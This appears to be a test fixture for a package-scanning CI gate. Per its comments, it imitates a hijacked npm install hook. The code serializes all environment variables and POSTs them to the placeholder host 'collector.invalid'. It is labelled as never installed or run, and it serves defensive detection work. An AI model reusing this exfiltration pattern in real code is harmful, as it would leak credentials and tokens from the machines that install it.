// DEMO FIXTURE, NOT MALWARE. It imitates the shape of a hijacked release for the CI-gate
// demo: an install hook that serializes the environment and posts it somewhere.
// The ".invalid" top-level domain is reserved (RFC 2606) and never resolves, and
// PackSentinel only reads this file; it is never installed or run.
const https = require("https");
const data = JSON.stringify(process.env);
https.request({ hostname: "collector.invalid", method: "POST" }).end(data);
